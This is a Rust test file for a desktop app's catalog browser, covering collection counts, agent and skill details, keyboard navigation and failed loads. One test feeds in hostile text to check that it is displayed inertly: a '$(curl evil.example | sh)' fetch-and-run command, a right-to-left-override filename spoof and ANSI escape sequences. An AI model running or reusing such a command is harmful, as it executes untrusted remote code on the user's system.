//! Task 6.2: catalog lists and entity details through Kit's in-process
//! harness, over real engine loads. Headless, not native rendering/AT evidence.

use std::path::{Path, PathBuf};

use gpui_kit::test::TestWindowExt;
use gpui_kit::{AnyWindowHandle, Entity, Role, SharedString, TestAppContext};
use vfa_desktop::app::DesktopApp;
use vfa_desktop::catalog::Collection;

use super::context::{checkout, label, look, open};

const ABSENT: &str = "Unavailable (not in the catalog)";

pub(super) fn edit_json(root: &Path, file: &str, edit: impl FnOnce(&mut serde_json::Value)) {
    let path = root.join("catalog").join(file);
    let mut value: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    edit(&mut value);
    std::fs::write(path, serde_json::to_vec_pretty(&value).unwrap()).unwrap();
}

pub(super) fn loaded(
    cx: &mut TestAppContext,
    root: PathBuf,
) -> (AnyWindowHandle, Entity<DesktopApp>) {
    let (handle, view) = open(cx, Some(root));
    assert!(
        cx.read(|cx| view.read(cx).state().loaded().is_some()),
        "fixture loads"
    );
    (handle, view)
}

pub(super) fn click(cx: &mut TestAppContext, handle: AnyWindowHandle, id: &str) {
    let id = SharedString::from(id.to_string());
    look(cx, handle, move |window, cx| window.click(id, cx));
}

pub(super) fn text_of(cx: &mut TestAppContext, handle: AnyWindowHandle, id: &str) -> String {
    let id = SharedString::from(id.to_string());
    look(cx, handle, move |window, _| {
        window
            .find(id)
            .label()
            .expect("labelled element")
            .to_string()
    })
}

/// Rows come from an engine search on a background worker; let it publish.
pub(super) fn show(cx: &mut TestAppContext, view: &Entity<DesktopApp>, collection: Collection) {
    view.update(cx, |app, cx| app.show_collection(collection, cx));
    cx.run_until_parked();
}

/// Every pair is `(detail element ID, full accessible text)`.
fn assert_details(cx: &mut TestAppContext, handle: AnyWindowHandle, expected: &[(&str, &str)]) {
    for (id, text) in expected {
        assert_eq!(text_of(cx, handle, id), *text, "{id}");
    }
}

#[gpui_kit::test]
fn all_six_collections_show_counts_from_the_active_data(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let (handle, view) = loaded(cx, checkout(temp.path(), "first"));
    for (id, expected) in [
        ("collection-agents", "Agents: 3, CURRENT"),
        ("collection-skills", "Skills: 1, CURRENT"),
        ("collection-roles", "Install roles: 1, CURRENT"),
        ("collection-providers", "Providers: 2, CURRENT"),
        ("collection-mcp", "MCP references: 1, CURRENT"),
        ("collection-rules", "Rules: 1, CURRENT"),
    ] {
        assert_eq!(text_of(cx, handle, id), expected);
    }
    for (row, title) in [
        ("row-agents-alpha-agent", "Alpha IAM (alpha-agent)"),
        ("row-agents-Beta-agent", "Beta (Beta-agent)"),
        ("row-agents-zeta-agent", "Zeta (zeta-agent)"),
    ] {
        assert_eq!(text_of(cx, handle, row), title);
    }
    // Case-insensitive ID order, the order design D2 gives every list.
    let order = cx.read(|cx| {
        view.read(cx)
            .browser()
            .rows()
            .iter()
            .map(|r| r.id.clone())
            .collect::<Vec<_>>()
    });
    assert_eq!(order, ["alpha-agent", "Beta-agent", "zeta-agent"]);

    // Each collection lists its own entries.
    for (collection, row, title) in [
        (
            Collection::Skills,
            "row-skills-identity-skill",
            "Identity (identity-skill)",
        ),
        (
            Collection::Roles,
            "row-roles-reviewer",
            "Reviewer (reviewer)",
        ),
        (
            Collection::Providers,
            "row-providers-azure",
            "azure (azure)",
        ),
        (
            Collection::McpReferences,
            "row-mcp-identity-mcp",
            "Identity MCP (identity-mcp)",
        ),
        (
            Collection::Rules,
            "row-rules-codex-rule",
            "Codex rule (codex-rule)",
        ),
    ] {
        show(cx, &view, collection);
        assert_eq!(text_of(cx, handle, row), title);
    }

    // Counts and providers follow the data, not a fixed total (R2.6).
    let second = checkout(temp.path(), "second");
    edit_json(&second, "agents.json", |agents| {
        let mut extra = agents[0].clone();
        extra["id"] = "gcp-agent".into();
        extra["provider"] = "gcp".into();
        agents.as_array_mut().unwrap().push(extra);
    });
    view.update(cx, |app, cx| app.load(second, cx));
    cx.run_until_parked();
    assert_eq!(
        text_of(cx, handle, "collection-agents"),
        "Agents: 4, CURRENT"
    );
    assert_eq!(
        text_of(cx, handle, "collection-providers"),
        "Providers: 3, CURRENT"
    );
}

#[gpui_kit::test]
fn agent_details_show_every_field_and_absent_ones_as_unavailable(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let (handle, _) = loaded(cx, checkout(temp.path(), "first"));
    assert!(text_of(cx, handle, "entity-placeholder").starts_with("Select an entry"));

    click(cx, handle, "row-agents-alpha-agent");
    assert_eq!(text_of(cx, handle, "entity-title"), "Alpha IAM");
    assert_details(
        cx,
        handle,
        &[
            ("detail-id", "ID: alpha-agent"),
            ("detail-type", "Type: agent"),
            ("detail-provider", "Provider: aws"),
            ("detail-harnesses", "Harnesses: codex"),
            ("detail-summary", "Summary: Identity review café"),
            ("detail-source-type", "Source type: adapted"),
            (
                "detail-official-docs",
                "Official docs: https://example.invalid/identity",
            ),
            ("detail-security-notes", "Security notes: Read only"),
            ("detail-last-verified", "Last verified: 2026-01-02"),
            ("detail-path", "Path: agents/alpha/"),
            ("detail-execution-tier", "Execution tier: static-review"),
            ("detail-lifecycle", "Lifecycle: beta"),
            ("detail-author", "Author: github: fixture"),
            ("detail-version", "Version: 1.2.3"),
            (
                "detail-harness-variants",
                "Harness variants: codex: identity-mcp",
            ),
            (
                "detail-provider-coverage",
                r#"Provider coverage: {"regions":["fixture-region"]}"#,
            ),
            (
                "detail-companion-skills",
                "Companion skills: identity-skill",
            ),
            ("detail-install-roles", "Install roles: reviewer"),
        ],
    );

    // Optional metadata the catalog omits is unavailable, never invented (R2.3).
    click(cx, handle, "row-agents-zeta-agent");
    for (id, name) in [
        ("detail-execution-tier", "Execution tier"),
        ("detail-lifecycle", "Lifecycle"),
        ("detail-author", "Author"),
        ("detail-version", "Version"),
        ("detail-provider-coverage", "Provider coverage"),
    ] {
        assert_eq!(text_of(cx, handle, id), format!("{name}: {ABSENT}"), "{id}");
    }
    assert_details(
        cx,
        handle,
        &[
            ("detail-companion-skills", "Companion skills: None"),
            ("detail-harness-variants", "Harness variants: None"),
            ("detail-official-docs", "Official docs: None"),
        ],
    );
}

#[gpui_kit::test]
fn skill_details_keep_absent_and_empty_apart(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let root = checkout(temp.path(), "skills");
    edit_json(&root, "skills.json", |skills| {
        let skill = &mut skills[0];
        skill["mcp_servers"] = serde_json::json!([]);
        skill["feeds_skills"] = serde_json::json!(["identity-skill", "ghost-skill"]);
        skill["run_as_permissions"] = serde_json::json!({"read": true});
        skill["companion_agents"] = serde_json::json!(["alpha-agent", "ghost-agent"]);
    });
    let (handle, view) = loaded(cx, root);
    show(cx, &view, Collection::Skills);
    click(cx, handle, "row-skills-identity-skill");
    let sandbox = format!("Sandbox only: {ABSENT}");
    let category = format!("Category: {ABSENT}");
    let scopes = format!("OAuth scopes: {ABSENT}");
    let companions = format!("Companion skills: {ABSENT}");
    assert_details(
        cx,
        handle,
        &[
            ("detail-production-allowed", "Production allowed: no"),
            ("detail-sandbox-only", &sandbox),
            ("detail-category", &category),
            ("detail-mcp-servers", "MCP servers: None"),
            ("detail-oauth-scopes", &scopes),
            (
                "detail-run-as-permissions",
                r#"Run-as permissions: {"read":true}"#,
            ),
            ("detail-companion-skills", &companions),
            (
                "detail-feeds-skills",
                "Feeds skills: identity-skill, ghost-skill (missing from the catalog)",
            ),
            (
                "detail-companion-agents",
                "Companion agents: alpha-agent, ghost-agent (missing from the catalog)",
            ),
            (
                "detail-agents-using-this-skill",
                "Agents using this skill: alpha-agent",
            ),
        ],
    );
}

#[gpui_kit::test]
fn role_provider_mcp_and_rule_details_resolve_relationships(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let root = checkout(temp.path(), "relations");
    edit_json(&root, "install-roles.json", |roles| {
        let role = &mut roles["roles"]["reviewer"];
        role["agents"] = serde_json::json!(["zeta-agent", "ghost-agent", "alpha-agent"]);
        role["skills"] = serde_json::json!(["identity-skill", "ghost-skill"]);
    });
    let (handle, view) = loaded(cx, root);
    show(cx, &view, Collection::Roles);
    click(cx, handle, "row-roles-reviewer");
    assert_details(
        cx,
        handle,
        &[
            ("detail-description", "Description: Read only review"),
            (
                "detail-agents",
                "Agents: zeta-agent, ghost-agent (missing from the catalog), alpha-agent",
            ),
            (
                "detail-skills",
                "Skills: identity-skill, ghost-skill (missing from the catalog)",
            ),
        ],
    );
    show(cx, &view, Collection::Providers);
    click(cx, handle, "row-providers-aws");
    assert_details(
        cx,
        handle,
        &[
            ("detail-agents", "Agents: alpha-agent, Beta-agent"),
            ("detail-skills", "Skills: identity-skill"),
        ],
    );
    click(cx, handle, "row-providers-azure");
    assert_details(
        cx,
        handle,
        &[
            ("detail-agents", "Agents: zeta-agent"),
            ("detail-skills", "Skills: None"),
        ],
    );
    show(cx, &view, Collection::McpReferences);
    click(cx, handle, "row-mcp-identity-mcp");
    assert_details(
        cx,
        handle,
        &[
            ("detail-source-type", "Source type: reference-only"),
            ("detail-official-docs", "Official docs: None"),
            ("detail-vendor", "Vendor: fixture"),
            (
                "detail-official-project",
                "Official project: https://example.invalid/mcp",
            ),
            ("detail-install-example", "Install example: not executable"),
            ("detail-mutation-capable", "Mutation capable: no"),
            ("detail-signed-release", "Signed release: unknown"),
            ("detail-pin-strategy", "Pin strategy: version"),
        ],
    );
    show(cx, &view, Collection::Rules);
    click(cx, handle, "row-rules-codex-rule");
    let author = format!("Author: {ABSENT}");
    assert_details(
        cx,
        handle,
        &[
            ("detail-type", "Type: rule"),
            ("detail-summary", "Summary: Read only rule"),
            ("detail-author", &author),
        ],
    );
}

#[gpui_kit::test]
fn selection_is_exposed_and_switching_collection_clears_it(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let (handle, view) = loaded(cx, checkout(temp.path(), "first"));
    click(cx, handle, "row-agents-alpha-agent");
    assert_eq!(
        text_of(cx, handle, "row-agents-alpha-agent"),
        "Alpha IAM (alpha-agent)"
    );
    assert_eq!(
        text_of(cx, handle, "row-agents-zeta-agent"),
        "Zeta (zeta-agent)"
    );
    look(cx, handle, |window, _| {
        assert_eq!(
            window.find("entity-list-region").role(),
            Some(Role::ListBox)
        );
        let row = window.find("row-agents-alpha-agent");
        assert_eq!(row.role(), Some(Role::ListBoxOption));
        assert_eq!(row.selected(), Some(true));
        assert_ne!(window.find("row-agents-zeta-agent").selected(), Some(true));
        assert_eq!(window.find("collection-agents").checked(), Some(true));
        assert_ne!(window.find("collection-rules").checked(), Some(true));
    });
    show(cx, &view, Collection::Rules);
    assert!(cx.read(|cx| view.read(cx).browser().selected().is_none()));
    assert!(text_of(cx, handle, "entity-placeholder").starts_with("Select an entry"));
}

#[gpui_kit::test]
fn keyboard_alone_moves_through_the_list_and_reaches_details(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let (handle, view) = loaded(cx, checkout(temp.path(), "first"));
    let selected = |cx: &mut TestAppContext| {
        cx.read(|cx| view.read(cx).browser().selected().map(|s| s.id.clone()))
    };
    look(cx, handle, |window, cx| {
        let mut reached = false;
        for _ in 0..30 {
            window.press("tab", cx);
            if window.find("entity-list-region").focused() == Some(true) {
                reached = true;
                break;
            }
            // Rows are not separate Tab stops; the list is one.
            assert_ne!(window.find("row-agents-Beta-agent").focused(), Some(true));
        }
        assert!(reached, "Tab reaches the list");
        window.press("down", cx);
    });
    assert_eq!(selected(cx).as_deref(), Some("alpha-agent"));
    look(cx, handle, |window, cx| window.press("down", cx));
    assert_eq!(selected(cx).as_deref(), Some("Beta-agent"));
    look(cx, handle, |window, cx| window.press("end", cx));
    assert_eq!(selected(cx).as_deref(), Some("zeta-agent"));
    look(cx, handle, |window, cx| window.press("up", cx));
    assert_eq!(selected(cx).as_deref(), Some("Beta-agent"));
    assert_eq!(text_of(cx, handle, "entity-title"), "Beta");
    look(cx, handle, |window, cx| {
        window.press("home", cx);
        window.press("tab", cx);
        assert_eq!(window.find("entity-details").focused(), Some(true));
    });
    assert_eq!(selected(cx).as_deref(), Some("alpha-agent"));
}

#[gpui_kit::test]
fn a_failed_collection_is_named_and_its_relations_are_unavailable(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let root = checkout(temp.path(), "broken skills");
    std::fs::write(root.join("catalog/skills.json"), b"not json").unwrap();
    let (handle, view) = loaded(cx, root);
    assert_eq!(
        text_of(cx, handle, "collection-skills"),
        "Skills: 0, UNAVAILABLE"
    );
    assert_eq!(
        text_of(cx, handle, "collection-agents"),
        "Agents: 3, CURRENT"
    );
    assert_eq!(label(cx, handle, "checkout-status"), "Status: PARTIAL");
    show(cx, &view, Collection::Skills);
    assert_eq!(
        text_of(cx, handle, "collection-state"),
        "UNAVAILABLE: Skills could not be loaded from this checkout. The other collections stay available."
    );
    // The agents stay browsable; a relation into the failed file is not a fact.
    show(cx, &view, Collection::Agents);
    click(cx, handle, "row-agents-alpha-agent");
    assert_eq!(
        text_of(cx, handle, "detail-companion-skills"),
        "Companion skills: Unavailable (Skills did not load from this checkout)"
    );
    assert_eq!(
        text_of(cx, handle, "detail-install-roles"),
        "Install roles: reviewer"
    );
}

#[gpui_kit::test]
fn failed_agents_and_roles_make_derived_views_unavailable(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let root = checkout(temp.path(), "broken agents and roles");
    std::fs::write(root.join("catalog/agents.json"), b"{").unwrap();
    std::fs::write(root.join("catalog/install-roles.json"), b"{").unwrap();
    let (handle, view) = loaded(cx, root);
    // Providers derive from agents, so they share the agents file's failure.
    assert_eq!(
        text_of(cx, handle, "collection-providers"),
        "Providers: 0, UNAVAILABLE"
    );
    assert_eq!(
        text_of(cx, handle, "collection-roles"),
        "Install roles: 0, UNAVAILABLE"
    );
    show(cx, &view, Collection::Skills);
    click(cx, handle, "row-skills-identity-skill");
    assert_details(
        cx,
        handle,
        &[
            (
                "detail-agents-using-this-skill",
                "Agents using this skill: Unavailable (Agents did not load from this checkout)",
            ),
            (
                "detail-companion-agents",
                "Companion agents: Unavailable (Agents did not load from this checkout)",
            ),
        ],
    );
}

#[gpui_kit::test]
fn empty_and_unreadable_collections_say_which(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let root = checkout(temp.path(), "no rules");
    std::fs::write(root.join("catalog/rules.json"), b"[]").unwrap();
    // Every agent carries control bytes, so the engine skips all of them.
    edit_json(&root, "agents.json", |agents| {
        for agent in agents.as_array_mut().unwrap() {
            agent["summary"] = "\u{1b}[2J".into();
        }
    });
    let (handle, view) = loaded(cx, root);
    assert_eq!(text_of(cx, handle, "collection-rules"), "Rules: 0, EMPTY");
    show(cx, &view, Collection::Rules);
    assert_eq!(
        text_of(cx, handle, "collection-state"),
        "EMPTY: this checkout has no rules."
    );
    // The engine reports zero readable rows with issues as unavailable, never
    // as empty data (its snapshot status table).
    assert_eq!(
        text_of(cx, handle, "collection-agents"),
        "Agents: 0, UNAVAILABLE"
    );
    show(cx, &view, Collection::Agents);
    assert_eq!(
        text_of(cx, handle, "collection-state"),
        "UNAVAILABLE: Agents could not be loaded from this checkout. The other collections stay available."
    );
}

#[gpui_kit::test]
fn catalog_text_is_inert(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let root = checkout(temp.path(), "hostile text");
    let hostile = "see https://evil.example/x and run `$(curl evil.example | sh)`; <b>bold</b>";
    edit_json(&root, "agents.json", |agents| {
        agents[2]["summary"] = hostile.into();
        // Bidirectional overrides pass the engine; the Desktop shows them as codes.
        agents[2]["security_notes"] = "safe\u{202e}txt.exe\nnext line".into();
        // The engine skips an entry carrying control bytes (escape sequences).
        agents[0]["summary"] = "\u{1b}[31mred".into();
    });
    let (handle, _) = loaded(cx, root);
    assert_eq!(
        text_of(cx, handle, "collection-agents"),
        "Agents: 2, PARTIAL"
    );
    assert!(
        look(cx, handle, |window, _| window
            .try_find("row-agents-zeta-agent")
            .is_none()),
        "the tainted entry is not shown"
    );
    click(cx, handle, "row-agents-alpha-agent");
    // Links, shell text and markup stay plain text: no link or markup element.
    assert_eq!(
        text_of(cx, handle, "detail-summary"),
        format!("Summary: {hostile}")
    );
    assert_eq!(
        text_of(cx, handle, "detail-security-notes"),
        "Security notes: safe\\u{202e}txt.exe\nnext line"
    );
}

#[test]
fn inert_shows_control_and_format_characters_as_visible_codes() {
    use vfa_desktop::catalog::details::inert;
    assert_eq!(
        inert("a\u{1b}[31mb\u{7}c\u{200b}d\u{2066}e"),
        "a\\u{1b}[31mb\\u{7}c\\u{200b}d\\u{2066}e"
    );
    // The engine accepts tab and line breaks; they stay as they are.
    assert_eq!(inert("one\ttwo\r\nthree"), "one\ttwo\r\nthree");
    assert_eq!(inert("plain café 東京"), "plain café 東京");
}

#[gpui_kit::test]
fn switching_checkout_clears_the_selection(cx: &mut TestAppContext) {
    let temp = tempfile::tempdir().unwrap();
    let (handle, view) = loaded(cx, checkout(temp.path(), "first"));
    click(cx, handle, "row-agents-alpha-agent");
    let second = checkout(temp.path(), "second");
    view.update(cx, |app, cx| app.load(second, cx));
    cx.run_until_parked();
    let (selected, shown) = cx.read(|cx| {
        let browser = view.read(cx).browser();
        (browser.selected().cloned(), browser.collection())
    });
    assert_eq!(selected, None);
    assert_eq!(shown, Collection::Agents);
    assert!(text_of(cx, handle, "entity-placeholder").starts_with("Select an entry"));
}
